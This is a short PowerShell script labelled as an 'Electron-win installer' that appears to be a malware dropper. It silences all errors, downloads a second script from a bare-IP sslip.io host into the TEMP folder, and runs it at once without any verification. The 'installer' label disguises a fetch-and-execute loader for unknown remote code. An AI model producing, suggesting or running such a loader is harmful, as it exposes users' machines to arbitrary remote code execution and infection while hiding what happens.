# Electron-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Electron-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Electron-win.ps1' -OutFile $p
& $p
